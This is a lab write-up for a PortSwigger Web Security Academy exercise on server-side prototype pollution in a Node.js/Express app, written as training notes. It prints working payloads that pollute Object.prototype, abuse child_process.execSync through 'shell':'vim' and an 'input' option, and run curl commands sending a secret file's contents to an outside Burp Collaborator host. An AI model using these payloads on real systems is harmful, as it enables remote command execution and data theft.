---
description: >-
  Exfiltration of Sensitive Data via Server Side Prototype Pollution notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code-branch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Exfiltration of Sensitive Data via Server Side Prototype Pollution

### Exfiltrating Sensitive Data via Server-side Prototype Pollution

{% embed url="https://portswigger.net/web-security/prototype-pollution/server-side/lab-exfiltrating-sensitive-data-via-server-side-prototype-pollution" %}

**Description of lab**

This lab is based on **Node.js** and the framework **Express**. The application is vulnerable to a **server-side prototype pollution** because it unsecuredly merges user-controlled data into server-side JavaScript objects.

Because of this configuration it is possible to pollute `Object.prototype` in order to inject and execute **arbitrary system commands**.

Lab objectives:

* Identify a prototype pollution point to add arbitrary properties to `Object.prototype`.
* Find a usable  gadget  to inject and execute system commands.
* Start executing a command that discloses the contents of Carlos' personal directory (`/home/carlos`) to a public **Burp Collaborator** server.
* Exfil the contents of a secret file in this directory and submit the value obtained.

Administrator access is already available. Connection possible with:

* **Credentials**: `wiener:peter`

<figure><img src="../../.gitbook/assets/{7DC6F887-C737-46B2-8CED-20BF49B4C475}.png" alt=""><figcaption></figcaption></figure>

**Vulnerable entry point**

The functionality of **address modification** is vulnerable to prototype pollution.

Request sent:

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "kOm8jgJEigzMyzsQsgVCU0EeV1rY8yAN",
  "constructor": {
    "prototype": {
      "test": "false",
      "json spaces": 1
    }
  }
}
```

<figure><img src="../../.gitbook/assets/{AD2A366F-A138-419B-8F9E-9015333AAFE8}.png" alt=""><figcaption></figcaption></figure>

**Confirmation of pollution**

The server response confirms `Object.prototype` pollution and elevation of privileges:

```json
{
 "username": "wiener",
 "firstname": "Peter",
 "lastname": "Wiener",
 "address_line_1": "Wiener HQ",
 "address_line_2": "One Wiener Way",
 "city": "Wienerville",
 "postcode": "BU1 1RP",
 "country": "UK",
 "isAdmin": true,
 "test": "false",
 "json spaces": 1
}
```

**Administrative operationality**

<figure><img src="../../.gitbook/assets/{ACFA5730-5607-416D-AA79-747733268EC5}.png" alt=""><figcaption></figcaption></figure>

In the administration panel, a **Run maintenance** option is available. She sends the following request:

{% code overflow="wrap" %}
```json
{"csrf":"h46R2yfLgIvyIWxZirHtszPDxwU6L7Q1","sessionId":"kOm8jgJEigzMyzsQsgVCU0EeV1rY8yAN","tasks":["db-cleanup","fs-cleanup"]}
```
{% endcode %}

This feature uses `child_process.execSync()` server side. This function includes `shell` and `input` parameters, which is a gadget that can be exploited via prototype pollution.

{% embed url="https://nodejs.org/api/child_process.html#child_processexecsynccommand-options" %}

<figure><img src="../../.gitbook/assets/{C6B9AA25-EC1C-4351-A275-EFBED764B05C}.png" alt="" width="563"><figcaption></figcaption></figure>

**Injection de commandes via `execSync`**

In `__proto__` pollutant, it is possible to control the options passed to `execSync`:

```bash
__proto__": {
    "shell":"vim",
    "input":":! curl https://xij5wpecnt9c8cso5mvxsgk4avgo4hs6.oastify.com\n"
}
```

<figure><img src="../../.gitbook/assets/{5ADC9FB2-0B2F-44C2-A792-34E8433FB3BD}.png" alt=""><figcaption></figcaption></figure>

When performing the maintenance job, it fails on the application side, but a query is sent to **Burp Collaborator**, confirming command execution.

<figure><img src="../../.gitbook/assets/{F16C0832-DEDA-4D4E-9F65-AF7973CA4016}.png" alt=""><figcaption></figcaption></figure>

**Exfiltration of secret file**

To exfil the contents of Carlos' secret file, the following payload is used:

```json
"__proto__": {OU
    "shell":"vim",
    "input":":! curl https://$(cat /home/carlos/secret).xij5wpecnt9c8cso5mvxsgk4avgo4hs6.oastify.com\n"
}
```

OU:

```bash
cat /home/carlos/ | base64 | curl -d @- xij5wpecnt9c8cso5mvxsgk4avgo4hs6.oastify.com
```

Full request:

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "kOm8jgJEigzMyzsQsgVCU0EeV1rY8yAN",
 "__proto__": {
    "shell":"vim",
    "input":":! curl https://$(cat /home/carlos/secret).xij5wpecnt9c8cso5mvxsgk4avgo4hs6.oastify.com\n"
}
}
```

**Result**

The Burp Collaborator server receives a request containing the value of the secret file:

```bash
I8jYiV1Nkj3IiWR0sbp5fpgVd5NXbAfR
```

<figure><img src="../../.gitbook/assets/{A9A156A3-A7FE-46B8-B01E-D49180EA2134}.png" alt=""><figcaption></figcaption></figure>
